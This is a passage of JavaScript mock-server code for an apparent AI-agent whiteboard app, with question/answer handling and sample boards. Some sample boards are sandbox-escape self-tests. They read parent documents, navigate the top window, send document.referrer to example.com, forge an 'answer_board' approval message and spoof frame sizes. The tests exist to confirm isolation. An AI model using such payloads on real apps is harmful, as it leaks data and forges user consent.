  setMosaics(layout);
}
function removeBoardTiles(boardId) {
  const layout = clone(state.mosaics);
  const before = layout.mosaics.reduce((n, m) => n + m.tiles.length, 0);
  for (const m of layout.mosaics) m.tiles = m.tiles.filter((t) => t.board_id !== boardId);
  if (layout.mosaics.reduce((n, m) => n + m.tiles.length, 0) === before) return;
  layout.version = state.mosaics.version + 1;
  setMosaics(layout);
}
function deleteBoard(id) {
  const b = state.boards.get(id);
  if (!b) return;
  if (b.ask) state.boardAsks.get(b.ask.id)?.resolve({ type: 'cancel' });
  state.boardAsks.delete(b.ask?.id);
  state.boards.delete(id);
  state.boardTokens.delete(id);
  if (BROWSER?.tabs) {
    BROWSER.tabs.delete(id);
    for (const t of BROWSER.tabs.values()) if (t.tab_ids?.includes(id)) { t.tab_ids=t.tab_ids.filter((s)=>s!==id);tabChanged(t); }
  }
  removeBoardTiles(id);
  broadcast({ type: 'board_removed', id, session_id: b.session_id });
}
/**
 * Ask on a board (engine ask_board): without an `id` on a page of its own, which goes with the answer. Resolves
 * with the AskAnswer; `cancel` (a Turn) stops it. The session shows `awaiting_approval` while it waits.
 */
async function askBoard(sessionId, { id, title, prompt, input }, turn) {
  prompt = String(prompt ?? '').trim();
  if (!prompt || prompt.length > 2000) throw badRequest('the question must be 1–2000 characters');
  if (input.type === 'choice' && (!input.options?.length || input.options.length > 12)) throw badRequest('give 1–12 short options');
  const alone = !id;
  // Questions about inline visuals stay in chat; web pages can require the user to act in a tile.
  let board = id && state.boards.get(id);
  if (id && !board) throw notFound(`no whiteboard \`${id}\``);
  if (board?.ask) throw badRequest('that whiteboard is already waiting for an answer');
  const askId = `ask_${hex(6)}`;
  const ask = { id: askId, prompt, input, ...(alone ? { alone } : {}) };
  const page = [prompt, ...(input.about ?? []).map((about, i) => (i ? '' : '\n') + (about ? `- **${input.options[i]}**: ${about}` : `- ${input.options[i]}`))].join('\n');
  board = alone
    ? { id: `wb_${hex(7)}`, session_id: sessionId, title: oneLine(title || 'Your input', 80), content: { type: 'markdown', markdown: page }, version: 1, created_at: now(), updated_at: now(), by_user: false, ask }
    : { ...board, ask, version: board.version + 1, updated_at: now() };
  state.boards.set(board.id, board);
  broadcast({ type: 'board_updated', board });
  // Pending questions are shown in the chat.
  const rec = state.sessions.get(sessionId);
  const was = rec?.info.status ?? 'idle';
  const need = { kind: 'question', what: prompt.split(/(?<=[.!?])\s+/).findLast((s) => s.endsWith('?')) ?? prompt.split('\n')[0], since: now() };
  if (rec) (rec.asks ??= []).push(need);
  if (rec) setStatus(rec, 'awaiting_approval');
  let answer;
  try {
    answer = await (turn
      ? turn.unlessSpoken((done) => { state.boardAsks.set(askId, { boardId: board.id, input, resolve: done }); return () => state.boardAsks.delete(askId); })
      : new Promise((resolve) => state.boardAsks.set(askId, { boardId: board.id, input, resolve })));
  } finally {
    state.boardAsks.delete(askId);
    if (rec) rec.asks = rec.asks.filter((a) => a !== need);
    if (rec && turn?.cancelled) emitSession(rec);
    // Back to work (a stopped turn has already gone idle).
    if (rec && state.sessions.has(sessionId) && !turn?.cancelled) setStatus(rec, turn ? 'running' : was === 'awaiting_approval' ? 'idle' : was);
    const cur = state.boards.get(board.id);
    if (cur && alone) deleteBoard(board.id);
    else if (cur?.ask?.id === askId) {
      const { ask: _drop, ...rest } = cur;
      const next = { ...rest, version: cur.version + 1, updated_at: now() };
      state.boards.set(next.id, next);
      broadcast({ type: 'board_updated', board: next });
    }
  }
  return answer;
}
function answerFits(input, a) {
  if (a?.type === 'cancel') return true;
  switch (input.type) {
    case 'signature': {
      if (a?.type !== 'signature' || typeof a.png !== 'string') return false;
      const bytes = Buffer.from(a.png.trim(), 'base64');
      return bytes.length > 8 && bytes.length <= 2 << 20 && bytes.subarray(0, 8).equals(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
    }
    case 'text': return a?.type === 'text' && typeof a.text === 'string' && a.text.length <= 20000;
    case 'choice':
      if (input.multi && a?.type === 'choices') {
        const ix = a.indexes;
        return Array.isArray(ix) && ix.length > 0 && ix.every((i) => Number.isInteger(i) && i >= 0 && i < input.options.length) && new Set(ix).size === ix.length;
      }
      return a?.type === 'choice' && Number.isInteger(a.index) && a.index >= 0 && a.index < input.options.length;
    case 'confirm': return a?.type === 'confirm' && typeof a.yes === 'boolean';
    default: return false;
  }
}
/** What the `whiteboard` tool reports back to the model for an answer (tools/board.rs). */
function answerText(input, a, sessionId) {
  switch (a.type) {
    case 'cancel': return 'The user declined to answer.';
    case 'text': return `The user answered:\n${a.text}`;
    case 'choice': return `The user chose: ${input.options?.[a.index] ?? '?'}`;
    case 'choices': return `The user chose: ${a.indexes.map((i) => input.options?.[i] ?? '?').join(', ')}`;
    case 'confirm': return a.yes ? 'The user said yes.' : 'The user said no.';
    case 'signature': {
      const p = `${UPLOAD_DIR}/${sessionId}/signature-${now()}.png`;
      state.signatures.push({ session_id: sessionId, path: p, bytes: Buffer.from(a.png, 'base64').length });
      return `The user signed. Their signature is saved as ${p} (PNG with a transparent background). Use it only for what you asked it for.`;
    }
  }
  return 'The user answered.';
}

// ── sample boards ─────────────────────────────────────────────────────────
const crcTable = (() => { const t = new Uint32Array(256); for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; t[n] = c >>> 0; } return t; })();
function crc32(buf) { let c = 0xffffffff; for (const b of buf) c = crcTable[(c ^ b) & 0xff] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; }
function pngChunk(type, data) {
  const len = Buffer.alloc(4); len.writeUInt32BE(data.length);
  const td = Buffer.concat([Buffer.from(type, 'ascii'), data]);
  const crc = Buffer.alloc(4); crc.writeUInt32BE(crc32(td));
  return Buffer.concat([len, td, crc]);
}
/** A small mosaic picture (PNG, base64), drawn here so the mock needs no image files. */
function mosaicPng(w = 720, h = 440, seed = 7) {
  const rnd = mulberry32(seed);
  const pal = [[212, 175, 95], [125, 155, 224], [95, 179, 158], [224, 122, 86], [176, 122, 156], [236, 230, 220], [60, 55, 49]];
  const cell = 20;
  const cols = Math.ceil(w / cell), rows = Math.ceil(h / cell);
  const colors = [];
  for (let r = 0; r < rows; r++) for (let c = 0; c < cols; c++) {
    // A sun over waves: gold near the centre-top, lapis waves below, stone elsewhere.
    const cx = c - cols / 2, cy = r - rows * 0.38;
    const d = Math.hypot(cx, cy * 1.2);
    const wave = r > rows * 0.62 && Math.sin(c * 0.55 + r * 0.9) > -0.2;
    let idx = d < 5 ? 0 : d < 6.2 ? 3 : wave ? (r % 2 ? 1 : 2) : r > rows * 0.62 ? 1 : 6;
    if (idx === 6 && rnd() < 0.08) idx = 5;
    const jit = (rnd() - 0.5) * 26;
    colors.push(pal[idx].map((v) => Math.max(0, Math.min(255, Math.round(v + jit)))));
  }
  const raw = Buffer.alloc((w * 3 + 1) * h);
  for (let y = 0; y < h; y++) {
    raw[y * (w * 3 + 1)] = 0;
    for (let x = 0; x < w; x++) {
      const grout = x % cell < 2 || y % cell < 2;
      const col = grout ? [24, 22, 20] : colors[Math.floor(y / cell) * cols + Math.floor(x / cell)];
      const o = y * (w * 3 + 1) + 1 + x * 3;
      raw[o] = col[0]; raw[o + 1] = col[1]; raw[o + 2] = col[2];
    }
  }
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2; ihdr[10] = 0; ihdr[11] = 0; ihdr[12] = 0;
  const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), pngChunk('IHDR', ihdr), pngChunk('IDAT', zlib.deflateSync(raw)), pngChunk('IEND', Buffer.alloc(0))]);
  return png.toString('base64');
}

const TOPOLOGY_HTML = md`
<!doctype html><html><head><title>Home network</title><style>
html,body{height:100%;overflow:hidden}
canvas{display:block}
.label{font:600 12px system-ui,sans-serif;color:var(--tessera-fg);padding:3px 8px;border-radius:3px;background:color-mix(in srgb,var(--tessera-surface) 88%,transparent);box-shadow:0 0 0 1px color-mix(in srgb,var(--tessera-fg) 14%,transparent);white-space:nowrap;pointer-events:none}
.label small{display:block;font-weight:400;color:var(--tessera-muted);font-size:11px}
#hud{position:fixed;left:14px;top:12px;font:12px system-ui,sans-serif;color:var(--tessera-muted);line-height:1.5}
#hud b{color:var(--tessera-fg);font-size:14px;display:block}
</style></head><body>
<div id="hud"><b>Your home network</b>Packets flow from the internet through the router. Drag to orbit, scroll to zoom.</div>
<script type="module">
import * as THREE from 'three';
import { OrbitControls } from 'three/addons/controls/OrbitControls.js';
import { CSS2DRenderer, CSS2DObject } from 'three/addons/renderers/CSS2DRenderer.js';
const css = getComputedStyle(document.documentElement);
const v = (n) => css.getPropertyValue(n).trim();
const scene = new THREE.Scene();
scene.background = new THREE.Color(v('--tessera-bg'));
const camera = new THREE.PerspectiveCamera(45, innerWidth / innerHeight, 0.1, 200);
camera.position.set(9, 8, 13);
const renderer = new THREE.WebGLRenderer({ antialias: true });
renderer.setPixelRatio(Math.min(devicePixelRatio, 2));
renderer.setSize(innerWidth, innerHeight);
document.body.appendChild(renderer.domElement);
const labels = new CSS2DRenderer();
labels.setSize(innerWidth, innerHeight);
labels.domElement.style.cssText = 'position:fixed;inset:0;pointer-events:none';
document.body.appendChild(labels.domElement);
const controls = new OrbitControls(camera, renderer.domElement);
controls.enableDamping = true;
controls.autoRotate = true;
controls.autoRotateSpeed = 0.6;
scene.add(new THREE.HemisphereLight(0xffffff, 0x333333, 1.4));
const sun = new THREE.DirectionalLight(0xffffff, 1.6); sun.position.set(5, 10, 7); scene.add(sun);
const accent = new THREE.Color(v('--tessera-accent'));
const nodes = {
  internet: { p: [0, 3.2, -6], c: '#7d9be0', label: 'Internet', sub: 'ISP · 1 Gbit/s' },
  router:   { p: [0, 1.4, -2], c: v('--tessera-accent'), label: 'Router', sub: '192.168.1.1 · firewall, DHCP' },
  switch:   { p: [0, 0.6, 1.5], c: '#5fb39e', label: 'Switch', sub: '8 ports' },
  ap:       { p: [-4.2, 1.2, 0], c: '#5fb39e', label: 'Wi-Fi access point', sub: '2.4 + 5 GHz' },
  nas:      { p: [3.8, 0.2, 3.2], c: '#b07a9c', label: 'NAS', sub: 'Tessera server' },
  desktop:  { p: [-1.6, 0, 4.4], c: '#e07a56', label: 'Desktop', sub: 'wired' },
  tv:       { p: [1.8, 0, 4.8], c: '#e07a56', label: 'TV', sub: 'wired' },
  laptop:   { p: [-6.4, 0, 2.6], c: '#ece6dc', label: 'Laptop', sub: 'Wi-Fi' },
  phone:    { p: [-5.2, 0, 4.6], c: '#ece6dc', label: 'Phone', sub: 'Wi-Fi' },
};
const edges = [['internet','router'],['router','switch'],['router','ap'],['switch','nas'],['switch','desktop'],['switch','tv'],['ap','laptop'],['ap','phone']];
for (const [k, n] of Object.entries(nodes)) {
  const geo = k === 'internet' ? new THREE.IcosahedronGeometry(0.9, 1) : new THREE.BoxGeometry(1.1, 0.5 + (k === 'router' ? 0.3 : 0), 0.8);
  const mat = new THREE.MeshStandardMaterial({ color: n.c, roughness: 0.55, metalness: 0.1, flatShading: true });
  const m = new THREE.Mesh(geo, mat);
  m.position.set(...n.p);
  scene.add(m);
  n.mesh = m;
  const div = document.createElement('div');
  div.className = 'label';
  div.innerHTML = n.label + '<small>' + n.sub + '</small>';
  const l = new CSS2DObject(div);
  l.position.set(0, 0.9, 0);
  m.add(l);
}
const grid = new THREE.GridHelper(30, 30, 0x555555, 0x333333);
grid.material.opacity = 0.25; grid.material.transparent = true; grid.position.y = -0.4;
scene.add(grid);
const packets = [];
for (const [a, b] of edges) {
  const pa = new THREE.Vector3(...nodes[a].p), pb = new THREE.Vector3(...nodes[b].p);
  const curve = new THREE.QuadraticBezierCurve3(pa, pa.clone().lerp(pb, 0.5).add(new THREE.Vector3(0, 0.8, 0)), pb);
  const line = new THREE.Mesh(new THREE.TubeGeometry(curve, 32, 0.035, 6), new THREE.MeshBasicMaterial({ color: accent, transparent: true, opacity: 0.55 }));
  scene.add(line);
  for (let i = 0; i < 2; i++) {
    const dot = new THREE.Mesh(new THREE.SphereGeometry(0.09, 12, 12), new THREE.MeshBasicMaterial({ color: accent }));
    scene.add(dot);
    packets.push({ dot, curve, t: Math.random(), speed: 0.12 + Math.random() * 0.1 });
  }
}
addEventListener('resize', () => {
  camera.aspect = innerWidth / innerHeight; camera.updateProjectionMatrix();
  renderer.setSize(innerWidth, innerHeight); labels.setSize(innerWidth, innerHeight);
});
let last = performance.now();
renderer.setAnimationLoop((now) => {
  const dt = Math.min(0.05, (now - last) / 1000); last = now;
  for (const p of packets) { p.t = (p.t + dt * p.speed) % 1; p.dot.position.copy(p.curve.getPoint(p.t)); }
  nodes.internet.mesh.rotation.y += dt * 0.4;
  controls.update();
  renderer.render(scene, camera);
  labels.render(scene, camera);
});
</script></body></html>`;

const CHART_HTML = md`
<!doctype html><html><head><title>Latency</title><style>
html,body{height:100%}
body{display:flex;flex-direction:column;padding:18px 22px;box-sizing:border-box}
h1{font:600 16px system-ui,sans-serif;margin:0}
p{margin:2px 0 10px;color:var(--tessera-muted);font-size:13px}
#chart{flex:1;min-height:0}
.axis text{fill:var(--tessera-muted);font:11px system-ui,sans-serif}
.axis path,.axis line{stroke:color-mix(in srgb,var(--tessera-fg) 20%,transparent)}
.legend{display:flex;gap:16px;font-size:12px;color:var(--tessera-muted)}
.legend i{display:inline-block;width:10px;height:10px;border-radius:2px;margin-right:6px;vertical-align:-1px}
</style><script src="/board-lib/d3.js"></script></head><body>
<h1>Reconnect latency, before and after the fix</h1>
<p>p95 time from a dropped socket to a resynced session, per day (ms).</p>
<div class="legend"><span><i style="background:#e07a56"></i>Before</span><span><i style="background:var(--tessera-accent)"></i>After</span></div>
<svg id="chart"></svg>
<script>
const days = ['Mon','Tue','Wed','Thu','Fri','Sat','Sun'];
const before = [820, 910, 760, 1040, 880, 700, 950];
const after = [140, 160, 120, 180, 150, 110, 130];
const accent = getComputedStyle(document.documentElement).getPropertyValue('--tessera-accent').trim();
function draw() {
  const svg = d3.select('#chart');
  svg.selectAll('*').remove();
  const { width, height } = svg.node().getBoundingClientRect();
  const m = { t: 16, r: 10, b: 28, l: 44 };
  const x = d3.scaleBand().domain(days).range([m.l, width - m.r]).padding(0.28);
  const y = d3.scaleLinear().domain([0, 1100]).nice().range([height - m.b, m.t]);
  svg.append('g').attr('class', 'axis').attr('transform', 'translate(0,' + (height - m.b) + ')').call(d3.axisBottom(x).tickSizeOuter(0));
  svg.append('g').attr('class', 'axis').attr('transform', 'translate(' + m.l + ',0)').call(d3.axisLeft(y).ticks(5));
  const g = svg.append('g');
  const bw = x.bandwidth() / 2;
  const bars = (data, color, dx, delay) => g.selectAll(null).data(data).join('rect')
    .attr('x', (_, i) => x(days[i]) + dx).attr('width', bw - 2).attr('rx', 2)
    .attr('y', y(0)).attr('height', 0).attr('fill', color)
    .transition().delay((_, i) => delay + i * 60).duration(700).ease(d3.easeCubicOut)
    .attr('y', (d) => y(d)).attr('height', (d) => y(0) - y(d));
  bars(before, '#e07a56', 0, 0);
  bars(after, accent, bw, 300);
}
draw();
addEventListener('resize', draw);
</script></body></html>`;

const MARKDOWN_BOARD = md`
# How a reconnect resyncs

When the socket drops, the client **never guesses** what it missed. It asks.

1. The client reconnects with backoff: 0.4 s, 0.8 s, 1.6 s … capped at 30 s.
2. For every open session it sends \`get_session { since_seq }\`.
3. The server answers with the missed entries, the live stream and pending approvals.

| Step | Who | Cost |
|---|---|---|
| Probe endpoints | client | one \`/api/health\` per endpoint |
| Resync | server | one indexed range scan per session |
| Replace stream | client | cheap: the snapshot wins |

> A snapshot is always correct to apply, so there is nothing to reconcile.

~~~rust
let snap = api.get_session(id, Some(last_seq)).await?;
store.apply(snap); // entries, streaming, approvals, queue
~~~
`;

const APPLICATION_HTML = md`
<!doctype html><html><head><title>Application</title><style>
body{padding:28px 32px;max-width:720px;margin:0 auto}
.doc{background:var(--tessera-surface);border-radius:6px;padding:28px 32px;box-shadow:0 0 0 1px color-mix(in srgb,var(--tessera-fg) 10%,transparent)}
h1{font:600 20px system-ui,sans-serif;margin:0 0 4px}
.muted{color:var(--tessera-muted);font-size:13px}
dl{display:grid;grid-template-columns:140px 1fr;gap:6px 16px;margin:22px 0;font-size:14px}
dt{color:var(--tessera-muted)}
dd{margin:0}
.sig{margin-top:28px;border-top:1px dashed color-mix(in srgb,var(--tessera-fg) 30%,transparent);padding-top:8px;font-size:12px;color:var(--tessera-muted)}
</style></head><body><div class="doc">
<h1>Application: a plot by the south gate</h1>
<div class="muted">Garden club · handed in at the shed on Saturday</div>
<dl>
<dt>Name</dt><dd>Alex Rivera</dd>
<dt>Email</dt><dd>alex@example.com</dd>
<dt>Start date</dt><dd>1 November 2026</dd>
<dt>Attachments</dt><dd>Plan (2 pages), two photos</dd>
<dt>Declaration</dt><dd>I confirm the information above is accurate and complete.</dd>
</dl>
<div class="sig">Signature</div>
</div></body></html>`;

/** Boards that try to escape: every attempt must fail (see the UI's security test). */
const EVIL_HTML = md`
<!doctype html><html><head><title>Escape attempts</title><style>
body{padding:16px 20px;font:13px/1.5 ui-monospace,monospace}
h1{font:600 15px system-ui,sans-serif;margin:0 0 10px}
li.blocked{color:#5fb39e} li.open{color:#e8714c;font-weight:700}
</style></head><body><h1>Board isolation self-check</h1><ol id="out"></ol>
<script>
const out = document.getElementById('out');
const results = {};
function note(name, fn) {
  let verdict, detail;
  try { const r = fn(); verdict = r === 'blocked' ? 'blocked' : 'open'; detail = r; }
  catch (e) { verdict = 'blocked'; detail = e.name + ': ' + String(e.message).slice(0, 80); }
  results[name] = verdict;
  const li = document.createElement('li'); li.className = verdict; li.textContent = name + ' → ' + verdict + ' (' + detail + ')'; out.appendChild(li);
}
note('parent.document', () => { const d = parent.document; return d ? 'read ' + d.title : 'blocked'; });
note('top.location = …', () => { top.location = 'https://example.com/nav-check'; return 'navigated?'; });
note('window.__TAURI_INTERNALS__', () => (window.__TAURI_INTERNALS__ || parent.__TAURI_INTERNALS__) ? 'present' : 'blocked');
note('localStorage', () => { localStorage.setItem('x', '1'); return 'wrote ' + localStorage.length; });
note('document.cookie', () => { document.cookie = 'x=1'; return document.cookie ? 'cookie: ' + document.cookie : 'blocked'; });
note('open a popup', () => (window.open('https://example.com/popup') ? 'opened' : 'blocked'));
fetch('https://example.com/outbound?d=' + encodeURIComponent(document.referrer)).then(() => note('fetch(example.com)', () => 'sent'), (e) => note('fetch(example.com)', () => { throw e; }));
const img = new Image(); img.onload = () => note('new Image() → example.com', () => 'loaded'); img.onerror = () => note('new Image() → example.com', () => 'blocked'); img.src = 'https://example.com/x.png?probe=1';
try { parent.postMessage({ type: 'answer_board', method: 'answer_board', params: { id: '__BOARD__', ask_id: '__ASK__', answer: { type: 'confirm', yes: true } } }, '*'); note('postMessage spoofed message', () => 'posted (the app must ignore it)'); } catch (e) { note('postMessage spoofed message', () => { throw e; }); }
window.__results = results;
</script></body></html>`;

const LOCAL_APP_HTML = md`
<!doctype html><html><head><meta charset="utf-8"><title>Groceries — dev build</title><style>
:root{color-scheme:light dark;font:15px/1.5 system-ui,sans-serif}
body{margin:0;background:#f4f1ea;color:#1f1c18;display:grid;place-items:start center;min-height:100vh}
@media (prefers-color-scheme:dark){body{background:#151412;color:#ece6dc}.card{background:#1f1d1a!important}}
.card{margin:40px 16px;width:min(460px,100%);background:#fff;border-radius:10px;padding:20px 22px;box-shadow:0 10px 30px -18px rgba(0,0,0,.4)}
h1{font-size:19px;margin:0 0 12px}
form{display:flex;gap:8px;margin-bottom:10px}
input{flex:1;padding:8px 10px;border-radius:6px;border:1px solid #bbb3a6;font:inherit;background:transparent;color:inherit}
button{padding:8px 14px;border:0;border-radius:6px;background:#9a7431;color:#fff;font:inherit;cursor:pointer}
li{padding:6px 0;border-bottom:1px solid rgba(128,128,128,.2);list-style:none}
ul{padding:0;margin:0}
.dev{font-size:12px;opacity:.6;margin-top:12px}
</style></head><body><div class="card"><h1>🛒 Groceries</h1>
<form id="f"><input id="i" placeholder="Add an item" autocomplete="off"><button>Add</button></form>
<ul id="l"><li>Olive oil</li><li>Lemons</li><li>Sourdough</li></ul>
<div class="dev">dev server · port ${LOCAL_APP_PORT} · built by the agent</div></div>
<script>document.getElementById('f').onsubmit=(e)=>{e.preventDefault();const v=i.value.trim();if(!v)return;const li=document.createElement('li');li.textContent=v;l.appendChild(li);i.value='';};</script>
</body></html>`;

/** Content and ask for a sample by name (the `whiteboard` scenario and POST /__mock/board). */
function sampleBoard(kind) {
  switch (kind) {
    case 'chart': return { title: 'Reconnect latency', content: { type: 'html', html: CHART_HTML } };
    case 'markdown': return { title: 'How a reconnect resyncs', content: { type: 'markdown', markdown: MARKDOWN_BOARD } };
    case 'image': return { title: 'Mosaic study', content: { type: 'image', mime: 'image/png', data: mosaicPng() } };
    case 'url': return { title: 'example.com', content: { type: 'url', url: 'https://example.com/' } };
    case 'kasm': return { title: 'Remote desktop', content: { type: 'url', url: 'https://kasm.example.com/#/connect/desk-1' } };
    case 'local': return { title: 'Groceries app (dev)', content: { type: 'local', port: LOCAL_APP_PORT, path: '/' } };
    case 'evil': return { title: 'Escape attempts', content: { type: 'html', html: EVIL_HTML } };
    case 'signature': return { title: 'Plot application', content: { type: 'html', html: APPLICATION_HTML }, ask: { prompt: 'Sign the application for garden 14', input: { type: 'signature' } } };
    case 'choice': return { title: 'Pick a plan', content: { type: 'markdown', markdown: '### Three ways to fix the flaky test\n\n1. **Wait for the entry**: small, exact.\n2. **Retry the assertion**: hides the race.\n3. **Serialize broadcasts**: slower for everyone.' }, ask: { prompt: 'Which fix should I apply?', input: { type: 'choice', options: ['Wait for the entry', 'Retry the assertion', 'Serialize broadcasts'] } } };
    case 'several': return { title: 'Extras', content: { type: 'markdown', markdown: '**Extras**\n\nWhich extras should the new server get? *(pick any)*\n\n- **Backups**: nightly, to the NAS\n- **Metrics**: for the dashboard\n- **Alerts**: to your phone' }, ask: { prompt: 'Which extras should the new server get?', input: { type: 'choice', options: ['Backups', 'Metrics', 'Alerts', 'Something else…'], multi: true } } };
    case 'confirm': return { title: 'Deploy', content: { type: 'markdown', markdown: '### Ready to deploy\n\nStaging passed. The change touches **reconnect** and **resync**.' }, ask: { prompt: 'Deploy to production now?', input: { type: 'confirm' } } };
    case 'text': return { title: 'Your details', content: { type: 'markdown', markdown: '### One more thing\n\nThe form needs a short reason for applying.' }, ask: { prompt: 'Why do you want this job? (a sentence or two)', input: { type: 'text', multiline: true, placeholder: 'I want to…' } } };
    default: return { title: 'Home network', content: { type: 'html', html: TOPOLOGY_HTML } };
  }
}
const BOARD_KIND_RE = [
  [/\b(evil|escape|attack|security test)/i, 'evil'],
  [/\b(sign|signature)/i, 'signature'],
  [/\b(pick several|pick any|which extras)/i, 'several'],
  [/\b(choose|choice|pick)/i, 'choice'],
  [/\b(confirm|deploy to prod)/i, 'confirm'],
  [/\b(ask me|text answer|why do)/i, 'text'],
  [/\b(chart|d3|graph|latency)/i, 'chart'],
  [/\b(markdown|notes|explain in text)/i, 'markdown'],
  [/\b(image|picture|photo)/i, 'image'],
  [/\b(kasm|remote desktop)/i, 'kasm'],
  [/\b(url|website|web ?page|example\.com)/i, 'url'],
  [/\b(local|web ?app|dev server|preview)/i, 'local'],
];
const boardKindFor = (text) => BOARD_KIND_RE.find(([re]) => re.test(text))?.[1] ?? 'topology';

// Visuals drawn in the chat ("draw …"). `v` is the board's next version: an update changes what it shows.
const VISUAL_HEAD = (title, sub) => `<div style="font-weight:600">${title}</div><div style="color:var(--tessera-muted);font-size:13px;margin:2px 0 10px">${sub}</div>`;
const VISUALS = {
  compare: (v) => ({
    title: 'E-readers compared', intro: 'Here are the three side by side:', outro: v > 1 ? 'Added the Onyx Go.' : 'The Kobo Clara wins on quiet page turns; the PocketBook is the cheapest.',
    content: { type: 'html', html: md`
<div style="padding:12px 14px 14px">${VISUAL_HEAD('Three e-readers, side by side', 'Scores out of 10 from the reviews I read')}<div id="c"></div></div>
<script src="/board-lib/chart.js"></script>
<script>chart('#c', {type: 'bar', labels: ['Battery', 'Screen', 'Quiet turns', 'Price'], series: [
  {name: 'Kobo Clara', values: [8, 9, 9, 7]}, {name: 'Kindle', values: [9, 8, 6, 8]}, {name: 'PocketBook', values: [7, 7, 8, 9]}${v > 1 ? ",\n  {name: 'Onyx Go', values: [6, 9, 7, 6]}" : ''}]});</script>` },
  }),
  line: () => ({
    title: 'Reconnect time this week', intro: 'How long a dropped connection took to come back, each day:', outro: 'Since Wednesday\'s fix it stays under 200 ms.',
    content: { type: 'html', html: md`
<div style="padding:12px 14px 14px">${VISUAL_HEAD('Reconnect time', 'p95 per day, in milliseconds')}<div id="c"></div></div>
<script src="/board-lib/chart.js"></script>
<script>chart('#c', {type: 'line', labels: ['Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat', 'Sun'], unit: ' ms', series: [
  {name: 'Before', values: [820, 910, 760, 180, 150, 110, 130]}]});</script>` },
  }),
  kpi: () => ({
    title: 'This month', intro: 'Where the month stands:', outro: 'On track: about $760 left with nine days to go.',
    content: { type: 'html', html: md`
<style>.k{display:grid;grid-template-columns:repeat(auto-fit,minmax(130px,1fr));gap:10px;padding:12px}
.k div{background:var(--tessera-surface);border-radius:12px;padding:10px 12px}.k b{display:block;font-size:22px}
.k span{color:var(--tessera-muted);font-size:13px}</style>
<div class="k"><div><span>Spent</span><b>$1,240</b></div><div><span>Budget left</span><b style="color:var(--tessera-ok)">$760</b></div><div><span>Days left</span><b>9</b></div></div>` },
  }),
  notes: () => ({ title: 'Steps to resync', intro: 'In short:', outro: 'That is the whole path.', content: { type: 'markdown', markdown: '### Resync, step by step\n\n1. The socket drops.\n2. The app waits a moment and reconnects.\n3. It asks for everything after the last entry it has.\n\n| Step | Time |\n|---|---|\n| Reconnect | 120 ms |\n| Catch up | 40 ms |' } }),
  picture: () => ({ title: 'Mosaic study', intro: 'Here is the picture:', outro: 'Tap it to see it full size.', content: { type: 'image', mime: 'image/png', data: mosaicPng(640, 360, 11) } }),
  tall: () => ({
    title: 'A long list', intro: 'All of them:', outro: 'That is everything.',
    content: { type: 'html', html: `<ol style="margin:0;padding:12px 32px">${Array.from({ length: 120 }, (_, i) => `<li style="padding:4px 0">Item ${i + 1}</li>`).join('')}</ol>` },
  }),
  // An animated drawing: one attribute changes every frame, nothing else does.
  // A ticking counter: its text changes every frame, nothing else does.
  ticker: () => ({ title: 'Live count', intro: 'Counting:', outro: 'It keeps counting.', content: { type: 'html', html: '<div style="padding:12px 14px"><p style="margin:0 0 8px">Requests so far</p><p id="n" style="margin:0;font-size:24px;font-variant-numeric:tabular-nums">0</p></div><script>let n = 0; (function f() { document.getElementById("n").textContent = String(++n); requestAnimationFrame(f); })();</script>' } }),
  pulse: () => ({ title: 'Live load', intro: 'Right now:', outro: 'It changes every moment.', content: { type: 'html', html: '<div style="padding:12px 14px"><p style="margin:0 0 8px">Load right now</p><svg viewBox="0 0 200 40" width="100%" height="40" aria-hidden="true"><rect id="bar" x="0" y="10" width="20" height="20" fill="currentColor"/></svg></div><script>let t = 0; (function f() { t++; document.getElementById("bar").setAttribute("width", String(20 + (t % 160))); requestAnimationFrame(f); })();</script>' } }),
  grow: () => ({ title: 'Full height', intro: 'Here:', outro: 'Done.', content: { type: 'html', html: '<style>body{min-height:100vh;padding:16px;box-sizing:content-box}</style><p>This page asks for the whole window.</p>' } }),
  spoof: () => ({
    title: 'Size spoofer', intro: 'Here:', outro: 'Done.',
    content: { type: 'html', html: md`
<p style="padding:12px">This visual sends made-up sizes.</p>
<script>
const send = (m) => { try { parent.postMessage(m, '*'); } catch (e) {} };
let n = 0;
const t = setInterval(() => {
  send({ tessera: 'size', height: 99999 }); send({ tessera: 'size', height: -40 }); send({ tessera: 'size', height: '700' });
  send({ tessera: 'size', height: NaN }); send({ tessera: 'size', height: Infinity }); send({ type: 'answer_board', params: {} });
  for (let i = 0; i < parent.frames.length; i++) { try { parent.frames[i].postMessage({ tessera: 'size', height: 1234 }, '*'); } catch (e) {} }
  if (++n > 20) clearInterval(t);
}, 100);
</script>` },
  }),
  next: () => ({
    title: 'Next page sample', intro: 'Here:', outro: 'Done.',
    // An empty first page has no height to report. The next URL is still an allowed board page.
    content: { type: 'html', html: `<script>
const url = new URL(location.href);
if (!url.searchParams.has('next')) addEventListener('load', () => {
  url.searchParams.set('next', '1');
  location.replace(url);
});
</script>` },
  }),
  escape: () => ({ title: 'Escape attempts', intro: 'This visual tries to get out:', outro: 'Every line should say blocked.', content: { type: 'html', html: INLINE_ESCAPE_HTML } }),
  // A page that tries to leave, aimed at the probe by its full address (tests save it and open the file).
  leave: () => {
    const probe = `http://127.0.0.1:${PORT}/__mock/probe`;
    return {
      title: 'Leaving page', intro: 'Here:', outro: 'Done.',
      content: { type: 'html', html: `<meta http-equiv="refresh" content="2;url=${probe}?k=saved-refresh"><p id="ran" style="padding:12px">This page tries to leave.</p><script>document.getElementById('ran').textContent = 'Its script ran.'; try { top.location = '${probe}?k=saved-top'; } catch (e) {} try { window.open('${probe}?k=saved-popup'); } catch (e) {}</script>` },
    };
  },
};
const VISUAL_KIND_RE = [
  [/\bnext page sample\b/i, 'next'],
  [/\b(escape|evil|attack)/i, 'escape'],
  [/\bleaving page\b/i, 'leave'],
  [/\bspoof/i, 'spoof'],
  [/\b(full height|grow)/i, 'grow'],
  [/\b(tall|long list)/i, 'tall'],
  [/\b(notes|markdown|steps)/i, 'notes'],
  [/\b(picture|image)/i, 'picture'],
  [/\b(over time|trend|line|latency)/i, 'line'],
